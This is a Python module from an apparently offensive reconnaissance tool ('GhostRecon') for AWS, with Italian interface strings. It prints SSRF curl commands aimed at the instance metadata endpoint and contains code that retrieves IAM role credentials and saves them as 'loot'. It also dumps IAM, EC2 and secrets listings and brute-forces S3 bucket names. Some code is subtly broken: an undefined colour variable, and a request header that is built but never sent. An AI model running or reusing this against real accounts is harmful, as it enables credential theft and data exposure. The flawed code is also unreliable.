# -*- coding: utf-8 -*-
"""
aws_enum.py — GhostRecon
AWS: metadata endpoint, IAM, S3, EC2, Lambda, secrets.
"""

import re
import json
import urllib.request
from pathlib import Path
from modules.output.ui import (
    section, info, ok, warn, err, found, tip, print_module_banner,
    print_menu, ask_choice, ask_string, ask_yes_no, pause,
    C, Y, G, R, M, W, BOLD, RST, DIM
)
from modules.output.utils import run, run_live, save_output, tool_ok, now_ts
from modules.output.alert_engine import analyze_and_alert


def menu_aws(session, jobs=None):
    target_ip = session.active_ip
    out_dir   = session.out_dir
    db        = session.db

    print_module_banner(
        "AWS CLOUD ENUMERATION",
        f"GhostRecon · target: {target_ip}",
        color=C
    )

    opts = [
        ("Metadata endpoint (SSRF)",  "169.254.169.254 — IAM role creds",           "new"),
        ("AWS CLI enum",              "IAM, S3, EC2, Lambda via aws cli",            "new"),
        ("S3 bucket scan",            "Bucket exposure + public access check",       "new"),
        ("IAM enum",                  "Users, roles, policies, keys",                "new"),
        ("EC2 enum",                  "Istanze, security groups, VPC",               "new"),
        ("Lambda enum",               "Funzioni Lambda esposte",                     "new"),
        ("Secrets Manager",           "Segreti esposti in Secrets Manager/SSM",     "new"),
        ("CloudTrail check",          "Verifica logging abilitato",                  "new"),
        ("AWS key brute (pacu/scout)","Testa key pair trovate",                      "new"),
        ("S3 bucket brute",           "Brute force nomi bucket pubblici",            "new"),
    ]

    while True:
        print_menu("AWS ENUM", opts, back=True)
        choice = ask_choice("Selezione", len(opts))
        if choice == 0:
            break
        elif choice == 1:
            _metadata_endpoint(target_ip, out_dir, db)
        elif choice == 2:
            _aws_cli_enum(out_dir, db)
        elif choice == 3:
            _s3_enum(target_ip, out_dir, db, jobs)
        elif choice == 4:
            _iam_enum(out_dir, db, jobs)
        elif choice == 5:
            _ec2_enum(out_dir, db, jobs)
        elif choice == 6:
            _lambda_enum(out_dir, db)
        elif choice == 7:
            _secrets_enum(out_dir, db)
        elif choice == 8:
            _cloudtrail_check(out_dir, db)
        elif choice == 9:
            _key_test_tips(out_dir)
        elif choice == 10:
            _s3_brute(out_dir, db, jobs)
        pause()


def _aws_cmd(cmd: str, out_dir: Path, fname: str, db=None, timeout=60) -> str:
    """Wrapper per comandi aws cli."""
    full_cmd = f"aws {cmd} --output json 2>&1"
    info(f"Comando: {Y}aws {cmd}{RST}")
    out, _ = run_live(full_cmd, timeout=timeout)
    if fname:
        save_output(out_dir, fname, out)
    return out


def _metadata_endpoint(target_ip, out_dir, db):
    section("AWS IMDS — Metadata Endpoint (169.254.169.254)")
    tip("Da usare in contesto SSRF su istanza EC2 o da dentro l'istanza")

    base = "http://169.254.169.254/latest"
    endpoints = [
        f"{base}/meta-data/",
        f"{base}/meta-data/iam/security-credentials/",
        f"{base}/meta-data/hostname",
        f"{base}/meta-data/public-ipv4",
        f"{base}/meta-data/instance-id",
        f"{base}/meta-data/placement/region",
        f"{base}/user-data",
        f"{base}/dynamic/instance-identity/document",
    ]

    print(f"\n  {B}Endpoint metadata da provare (SSRF/accesso diretto):{RST}\n")
    for ep in endpoints:
        print(f"  {Y}>{RST} {C}{ep}{RST}")

    print(f"\n  {B}Comandi curl per test SSRF:{RST}")
    ssrf_urls = [
        f"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        f"# Poi con il nome del ruolo trovato:",
        f"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME",
        f"# IMDSv2 (token required):",
        f"TOKEN=$(curl -s -X PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')",
        f"curl -s -H 'X-aws-ec2-metadata-token: $TOKEN' http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    ]
    for c in ssrf_urls:
        print(f"  {DIM}{c}{RST}")

    # Tenta accesso diretto (se siamo su EC2)
    if ask_yes_no("Tentare accesso diretto all'endpoint (solo se sei su EC2)?", default=False):
        try:
            url = f"{base}/meta-data/iam/security-credentials/"
            req = urllib.request.Request(url, headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
            with urllib.request.urlopen(url, timeout=3) as resp:
                role = resp.read().decode().strip()
            if role:
                found(f"IAM Role trovato: {C}{role}{RST}")
                cred_url = f"{base}/meta-data/iam/security-credentials/{role}"
                with urllib.request.urlopen(cred_url, timeout=3) as resp2:
                    creds_json = json.loads(resp2.read())
                found("Credenziali IAM temporanee ottenute!")
                ok(f"  AccessKeyId: {creds_json.get('AccessKeyId', '?')}")
                ok(f"  SecretAccessKey: {creds_json.get('SecretAccessKey', '?')[:8]}...")
                ok(f"  Token: {creds_json.get('Token', '?')[:20]}...")
                save_output(out_dir, "aws_metadata_creds.json", json.dumps(creds_json, indent=2))
                if db:
                    db.add_loot("aws_iam_creds", "metadata_creds",
                                content=json.dumps(creds_json), host_ip=target_ip)
        except Exception as e:
            info(f"Metadata non accessibile direttamente: {e}")


def _aws_cli_enum(out_dir, db):
    section("AWS CLI — Identity + Basic Enum")
    if not tool_ok("aws"):
        warn("AWS CLI non trovato. Installa: pip install awscli")
        return

    # Check identità corrente
    out = _aws_cmd("sts get-caller-identity", out_dir, "aws_identity.json", db)
    try:
        data = json.loads(out)
        found(f"Account: {C}{data.get('Account','?')}{RST}")
        found(f"ARN: {C}{data.get('Arn','?')}{RST}")
        found(f"UserId: {C}{data.get('UserId','?')}{RST}")
    except Exception:
        warn("Impossibile parsare identità AWS. Verifica credenziali.")
        tip("Configura: aws configure  oppure  export AWS_ACCESS_KEY_ID=...")


def _s3_enum(target_ip, out_dir, db, jobs):
    section("S3 Bucket Enumeration")
    if not tool_ok("aws"):
        warn("AWS CLI richiesto.")
        return

    # Lista bucket
    out = _aws_cmd("s3api list-buckets", out_dir, "aws_s3_buckets.json", db)
    try:
        data = json.loads(out)
        buckets = data.get("Buckets", [])
        if buckets:
            found(f"Bucket trovati: {len(buckets)}")
            for b in buckets:
                bname = b["Name"]
                ok(f"  {Y}s3://{bname}{RST}")
                # Check ACL
                acl_out = _aws_cmd(f"s3api get-bucket-acl --bucket {bname}", out_dir,
                                    f"aws_s3_acl_{bname}.json", timeout=15)
                if "AllUsers" in acl_out or "AuthenticatedUsers" in acl_out:
                    from modules.output.ui import alert_high
                    alert_high(f"S3 Bucket pubblicamente accessibile!", f"Bucket: {bname}")
                    if db:
                        db.add_vuln(target_ip or "aws", f"S3 Public Bucket: {bname}",
                                    cvss=7.5, desc="ACL AllUsers/AuthenticatedUsers")
                # Lista contenuto
                if ask_yes_no(f"Listare contenuto di s3://{bname}?", default=False):
                    _aws_cmd(f"s3 ls s3://{bname} --recursive --human-readable",
                             out_dir, f"aws_s3_list_{bname}.txt", timeout=30)
    except Exception:
        pass

    # Check bucket specifico
    bucket_name = ask_string("Bucket da testare manualmente (INVIO skip)", allow_empty=True)
    if bucket_name:
        _s3_bucket_check(bucket_name, out_dir, db, target_ip)


def _s3_bucket_check(bucket_name, out_dir, db, target_ip):
    """Test pubblico accesso a singolo bucket."""
    urls = [
        f"https://{bucket_name}.s3.amazonaws.com/",
        f"https://s3.amazonaws.com/{bucket_name}/",
    ]
    for url in urls:
        try:
            req = urllib.request.Request(url)
            with urllib.request.urlopen(req, timeout=5) as resp:
                content = resp.read().decode(errors="replace")
                if "ListBucketResult" in content:
                    found(f"Bucket pubblico! {C}{url}{RST}")
                    keys = re.findall(r"<Key>([^<]+)</Key>", content)
                    if keys:
                        ok(f"Files esposti: {len(keys)}")
                        for k in keys[:10]:
                            print(f"  {DIM}{k}{RST}")
                    save_output(out_dir, f"aws_s3_public_{bucket_name}.txt", content)
        except Exception:
            pass


def _iam_enum(out_dir, db, jobs):
    section("IAM Enumeration")
    if not tool_ok("aws"):
        warn("AWS CLI richiesto.")
        return

    queries = [
        ("iam list-users",                        "aws_iam_users.json"),
        ("iam list-groups",                       "aws_iam_groups.json"),
        ("iam list-roles",                        "aws_iam_roles.json"),
        ("iam list-policies --scope Local",       "aws_iam_policies.json"),
        ("iam get-account-password-policy",       "aws_iam_pwd_policy.json"),
        ("iam generate-credential-report",        "aws_iam_cred_report.json"),
    ]
    for cmd, fname in queries:
        _aws_cmd(cmd, out_dir, fname, db)
    ok("IAM dump completato. Controlla i JSON in output.")


def _ec2_enum(out_dir, db, jobs):
    section("EC2 Enumeration")
    if not tool_ok("aws"):
        warn("AWS CLI richiesto.")
        return

    queries = [
        ("ec2 describe-instances",                "aws_ec2_instances.json"),
        ("ec2 describe-security-groups",          "aws_ec2_secgroups.json"),
        ("ec2 describe-vpcs",                     "aws_ec2_vpcs.json"),
        ("ec2 describe-subnets",                  "aws_ec2_subnets.json"),
        ("ec2 describe-key-pairs",                "aws_ec2_keys.json"),
    ]
    for cmd, fname in queries:
        out = _aws_cmd(cmd, out_dir, fname, db, timeout=30)
        # Check security groups aperti
        if "0.0.0.0/0" in out and "IpPermissions" in out:
            warn("Security group con 0.0.0.0/0 trovato — controlla regole!")


def _lambda_enum(out_dir, db):
    section("Lambda Functions Enumeration")
    if not tool_ok("aws"):
        return
    out = _aws_cmd("lambda list-functions", out_dir, "aws_lambda_functions.json", db)
    try:
        data = json.loads(out)
        functions = data.get("Functions", [])
        if functions:
            found(f"Lambda functions: {len(functions)}")
            for f in functions:
                ok(f"  {Y}{f['FunctionName']}{RST}  Runtime: {f.get('Runtime','?')}  Role: {f.get('Role','?')[:40]}")
    except Exception:
        pass


def _secrets_enum(out_dir, db):
    section("Secrets Manager / SSM Parameter Store")
    if not tool_ok("aws"):
        return
    _aws_cmd("secretsmanager list-secrets", out_dir, "aws_secrets.json", db)
    _aws_cmd("ssm describe-parameters", out_dir, "aws_ssm_params.json", db, timeout=30)
    tip("Per leggere un segreto: aws secretsmanager get-secret-value --secret-id NAME")


def _cloudtrail_check(out_dir, db):
    section("CloudTrail — Logging Check")
    if not tool_ok("aws"):
        return
    out = _aws_cmd("cloudtrail describe-trails", out_dir, "aws_cloudtrail.json", db)
    if '"IsMultiRegionTrail": false' in out:
        warn("CloudTrail non multi-region — alcune regioni non loggate")
    if not out.strip() or "trails" not in out.lower():
        from modules.output.ui import alert_high
        alert_high("CloudTrail non configurato!", "Nessun audit logging attivo")
        if db:
            db.add_vuln("aws", "CloudTrail Disabled", cvss=7.0,
                        desc="Nessun audit trail configurato")


def _key_test_tips(out_dir):
    section("AWS Key Testing — Tools")
    print(f"\n  {B}Tool per testare AWS key pair trovate:{RST}\n")
    tools = [
        ("Pacu (exploitation framework)",
         "git clone https://github.com/RhinoSecurityLabs/pacu\ncd pacu && pip install -r requirements.txt\npython3 pacu.py"),
        ("ScoutSuite (security audit)",
         "pip install scoutsuite\nscout aws --access-key-id KEY --secret-access-key SECRET"),
        ("CloudSploit",
         "npm install -g @aquasecurity/cloudsploit\ncloudsploit scan --provider aws"),
        ("Prowler",
         "pip install prowler\nprowler aws"),
    ]
    for name, cmds in tools:
        print(f"  {Y}▶{RST} {W}{name}{RST}")
        for c in cmds.split("\n"):
            print(f"    {DIM}{c}{RST}")
        print()


def _s3_brute(out_dir, db, jobs):
    section("S3 Bucket Name Brute Force")
    company = ask_string("Nome azienda/target base (es. corpname)")
    patterns = [
        company,
        f"{company}-dev", f"{company}-prod", f"{company}-staging",
        f"{company}-backup", f"{company}-data", f"{company}-files",
        f"{company}-assets", f"{company}-media", f"{company}-logs",
        f"dev-{company}", f"prod-{company}", f"backup-{company}",
        f"{company}2024", f"{company}-internal", f"{company}-private",
    ]
    print(f"\n  {B}Bucket da testare:{RST}")
    found_buckets = []
    for bucket in patterns:
        url = f"https://{bucket}.s3.amazonaws.com/"
        try:
            req = urllib.request.Request(url)
            with urllib.request.urlopen(req, timeout=3) as resp:
                status = resp.status
                if status == 200:
                    found(f"Bucket pubblico: {C}{bucket}{RST}")
                    found_buckets.append(bucket)
                    if db:
                        db.add_vuln("aws", f"Public S3: {bucket}", cvss=7.5)
        except urllib.error.HTTPError as e:
            if e.code == 403:
                ok(f"  {Y}{bucket}{RST} → esiste (403 Forbidden)")
                found_buckets.append(f"{bucket} (private)")
        except Exception:
            pass

    if found_buckets:
        save_output(out_dir, "aws_s3_brute_found.txt", "\n".join(found_buckets))
    else:
        info("Nessun bucket trovato con i pattern comuni.")
